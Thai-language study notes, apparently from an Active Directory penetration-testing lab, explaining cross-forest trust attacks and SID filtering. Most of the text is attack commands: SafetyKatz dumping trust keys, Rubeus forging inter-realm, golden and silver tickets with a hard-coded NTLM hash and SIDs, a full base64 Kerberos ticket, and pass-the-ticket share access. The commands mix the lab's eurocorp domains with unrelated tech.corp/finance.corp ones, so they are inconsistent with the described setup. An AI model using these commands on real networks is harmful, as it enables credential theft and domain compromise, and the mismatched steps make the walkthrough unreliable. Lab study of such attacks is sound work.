# Cross Trust Attack กลุ่มที่ 2 — ข้าม Forest

---

## ก่อนอื่นต้องเข้าใจความต่างจากกลุ่มที่ 1

---

## กลุ่มที่ 1 vs กลุ่มที่ 2

```
กลุ่มที่ 1 (Child → Parent)
→ อยู่ใน Forest เดียวกัน
→ ใช้ sIDHistory ได้
→ ได้สิทธิ์ Enterprise Admin เลย!

กลุ่มที่ 2 (Cross Forest)
→ ต่าง Forest กัน
→ ใช้ sIDHistory ไม่ได้!
→ ได้แค่สิทธิ์ที่ Trust อนุญาตเท่านั้น
```

---

## ทำไม sIDHistory ใช้ไม่ได้ข้าม Forest?

เพราะ Windows มีระบบป้องกันชื่อ **SID Filtering** ครับ

```
ภายใน Forest เดียวกัน → เชื่อถือ sIDHistory
ข้าม Forest            → SID Filtering บล็อก sIDHistory ทันที!
```

เปรียบเหมือน

```
ภายในบริษัทเดียวกัน  → บัตรพนักงานเก่าใช้ได้
ข้ามไปบริษัทอื่น     → บัตรพนักงานเก่าใช้ไม่ได้เลย
                        ต้องแสดงบัตรที่บริษัทนั้นยอมรับเท่านั้น
```

---

## Forest ในแล็บนี้

```
moneycorp.local
    └── dollarcorp.moneycorp.local  ← เราอยู่ตรงนี้
    
eurocorp.local                      ← เป้าหมาย
    └── eu.eurocorp.local
            └── eu-sql
```

มี External Trust ระหว่าง dollarcorp และ eurocorp ครับ

---

## เป้าหมายของกลุ่มที่ 2

```
ไม่ใช่การได้ DA ของ eurocorp ครับ!

แต่คือ → เข้าถึง SharedwithDCorp Share 
          บน DC ของ eurocorp.local
```

---

## ขั้นตอนการโจมตี

**ขั้นที่ 1 — ดึง Trust Key ของ External Trust**

```powershell
.\Loader.exe -path .\SafetyKatz.exe -args "lsadump::evasive-trust /patch"
```

```powershell
C:\Users\Public\Loader.exe -path http://127.0.0.1:8080/SafetyKatz.exe -args "lsadump::evasive-trust /patch" "exit"
```

หรือ

```powershell
SafetyKatz.exe -Command '"lsadump::lsa /patch"'
```

→ ได้ **NTLM Hash ของ External Trust Key** มาครับ

---

**ขั้นที่ 2 — Forge Inter-realm TGT**

```powershell
.\Loader.exe -path .\Rubeus.exe -args "evasive-silver /service:krbtgt/finance.corp /rc4:837402eafa59aa1cc1155ed08f112df3 /sid:S-1-5-21-3132463012-610816204-3671931044 /user:FINANCE$ /nowrap"
```


```powershell
.\Loader.exe -path .\Rubeus.exe -args evasive-golden /service:krbtgt/tech.corp /rc4:837402eafa59aa1cc1155ed08f112df3 /sid:S-1-5-21-1600556212-896947471-994435180 /sids:S-1-5-21-3132463012-610816204-3671931044-519 /ldap /user:techadmin /nowrap
```

gemini
```powershell
.\Loader.exe -path .\Rubeus.exe -args evasive-golden /user:techadmin /domain:tech.corp /sid:S-1-5-21-1600556212-896947471-994435180 /rc4:837402eafa59aa1cc1155ed08f112df3 /service:krbtgt/finance.corp /ldap /target:finance.corp /ticket:trust_tgt.kirbi
```



```powershell
.\Rubeus.exe evasive-silver /service:krbtgt/finance.corp /rc4:837402eafa59aa1cc1155ed08f112df3 /sid:S-1-5-21-3132463012-610816204-3671931044 /user:FINANCE$ /domain:finance.corp /id:500 /groups:512,519,544,513 /nowrap /domain:finance.corp
```

ค่าสำคัญครับ

```
/rc4  → NTLM Hash ของ External Trust Key
/sid  → SID ของ dollarcorp
```

→ ได้ **Forged Ticket** เป็น Base64 มาครับ

| Entry                        | ใช้เมื่อไหร่                                   |
| ---------------------------- | ---------------------------------------------- |
| **[In] dollarcorp→eurocorp** | ✅ ปลอมตั๋วไปโจมตี eurocorp (Obj.20)            |
| [Out] eurocorp→dollarcorp    | ถ้า eurocorp โจมตี dollarcorp กลับ             |
| [In-1]                       | key เก่า ไม่ใช้แล้ว                            |
| [In] dollarcorp→moneycorp    | ใช้สำหรับ Obj.18 (child→parent) คนละ objective |

---

**ขั้นที่ 3 — เอา Ticket ไปขอเข้าถึง eurocorp**


```powershell
.\Loader.exe -path .\Rubeus.exe -args asktgs /service:krbtgt/finance.corp /dc:finance-dc.finance.corp /ptt /ticket:doIFKTCCBSWgAwIBBaEDAgEWooIEMzCCBC9hggQrMIIEJ6ADAgEFoQsbCVRFQ0guQ09SUKIeMBygAwIBAqEVMBMbBmtyYnRndBsJdGVjaC5jb3Jwo4ID8TCCA+2gAwIBF6EDAgEDooID3wSCA9slP0vwwL1bssdqp3WAnpzmEtGMYbF59LP+1WTkuKeEEpG2GuuYvku8h42QjjqaYVelKoniHt/GcnIB9DyaBLhOBGJwnLpKzARO7Zw//11rD7hw9yzfdxO48/V6VyMOX3X/de38NuTdr3l8FjPPdRNg0eJZYJ1nmMc0g57/QoNwsohw7qqQwYs/WRRpbMqVgNlYYmNaRrZ0xKj0FgiEHhB5pTqVqJnqyLEnrxYO4c2mmPsGGIoXPjtNRiU2Azz24MARhFL3N0SKNeVDm/qNY6Fb6/pMn99C+A8LrVMMWtvnxL3HNpLj6w2W1ZUYXh0tYYT4z+s5/Bdg2dm+ZArsM3DZnwG9jpZFmWLtda3qp/NyTSQugpaTskGzn1cKLfPJx7ALWLL9hc11POzjC9z0kYyx8qWKvqtJDTsLXRdg0iUiLX3eDLTcQFXp4PdBFfYLWMBP8Nc/G2+IUDKB8RZlhljuKYvWxCS7gjKRlPYdUJE4Kcz6x+9N7TJfMfNG1+WSW0vj81kVmNzZe3qcWC6R/lOTSdvglrB513tDIEt44LanmtiABlOymd0bRdoGQoe02hUECwtmRgFgPstFqfxQU2MnfqWp0YZzA04Z2MPEuRqPAVbbTzHGo5nKbTd2k6oeNchT88/XwELCPRu0BaDlSrxx+Ft02cRr/LXD8KMfAneCtvuLk6MLBUM4IT/OlrxKPGRhqSN3tDUYWQjHjx2Ga1idHy+kewiscHXtcR1DXAzT54FZ0u44Qs5R/fIWazpK0ENP35SGh8dPRGzr2pjkdSIkWMShg1rvZH0V9P9kmDVAt6pugYkgP68R+jGDnroAPYrPf4JE/Bb66EVON8Nqh8sFgyB3sDFDTYznMEn2nlfJkfnSmSGMBtlLOijAIvDQpimQS+VUdQVqvZuS4J9ksBBVBaCNfR3fetASbf1UNHHZ08yGOiBFauUCigK6qscfeL8hwJt7+esyI1i3rh/+KAT23z+vUWQOmhcz5wrK7mXbcCqQEL5MqMclXyRac4o0yIRp9/TS2ri+5Hxq89s3eZBkRHcVJPg9A8BYKHDxPMLxwknONQYlNt/gwRp2BR26jbjmYgVh0YdrYYNBAZLOwm7DxAhXQzna8kOG/dfa09Tnw6gN9ltoyXLAAZDwynTrUh6cNX4JHaZQngKzylj3HxghQCqHSRMLiyXYgtCQb/WgABRry00YVQNsgUX/m3g4S4JuLYAh8Robwwl6am2e6M3lT5cEbhUAzP7nQxX4leyISPHvToXJLsp1Uq0U6pU7XdNmBWX35Y2uJrUmLnna5lOt2iHCXfzb0FTYmWGjgeEwgd6gAwIBAKKB1gSB032B0DCBzaCByjCBxzCBxKAbMBmgAwIBF6ESBBAq1jRT8dRTwez9UK0tobr4oQsbCVRFQ0guQ09SUKIWMBSgAwIBAaENMAsbCXRlY2hhZG1pbqMHAwUAQKAAAKQRGA8yMDI2MDkyMjEzMDIyOVqlERgPMjAyNjA5MjIxMzAyMjlaphEYDzIwMjYwOTIyMjMwMjI5WqcRGA8yMDI2MDkyOTEzMDIyOVqoCxsJVEVDSC5DT1JQqR4wHKADAgECoRUwExsGa3JidGd0Gwl0ZWNoLmNvcnA=
```

```powershell
dir \\eurocorp-dc.eurocorp.local\SharedwithDCorp\
```

---

## เปรียบเทียบกลุ่มที่ 1 และ 2

```
กลุ่มที่ 1               กลุ่มที่ 2
Trust Key ภายใน Forest   Trust Key ข้าม Forest
ใช้ sIDHistory ได้        SID Filtering บล็อก
ได้ Enterprise Admin      ได้แค่ที่ Trust อนุญาต
```

---

## สรุปง่ายๆ

```
กลุ่มที่ 1 → เหมือนย้ายแผนก แต่ยังอยู่บริษัทเดิม
             บัตรเก่าใช้ได้ → ได้สิทธิ์สูงสุด

กลุ่มที่ 2 → ข้ามไปบริษัทอื่น
             บัตรเก่าใช้ไม่ได้ → ได้แค่ห้องที่เขาอนุญาต
```

---

อยากไปดูกลุ่มที่ 3 MSSQL Database Links ต่อเลยไหมครับ?




```powershell
# forge inter-realm ticket ในชื่อ FINANCE$
.\Rubeus.exe evasive-silver /service:krbtgt/finance.corp /rc4:837402eafa59aa1cc1155ed08f112df3 /sid:S-1-5-21-3132463012-610816204-3671931044 /user:FINANCE$ /domain:finance.corp /id:500 /groups:512,519,544,513 /nowrap /domain:finance.corp
```

หรือลอง inter-realm จริงๆ โดยใช้ TGT ของ FINANCE$:

```powershell
# ขอ TGT จริงของ FINANCE$ ก่อน
.\Rubeus.exe asktgt /user:FINANCE$ /ntlm:837402eafa59aa1cc1155ed08f112df3 /domain:tech.corp /dc:tech-dc.tech.corp /nowrap

# แล้วขอ inter-realm ticket เข้า finance.corp
.\Rubeus.exe asktgs /service:krbtgt/finance.corp /dc:tech-dc.tech.corp /ticket:doI... /ptt

# แล้วขอ cifs
.\Rubeus.exe asktgs /service:cifs/finance-dc.finance.corp /dc:finance-dc.finance.corp /ptt
```

ลองเลยครับ!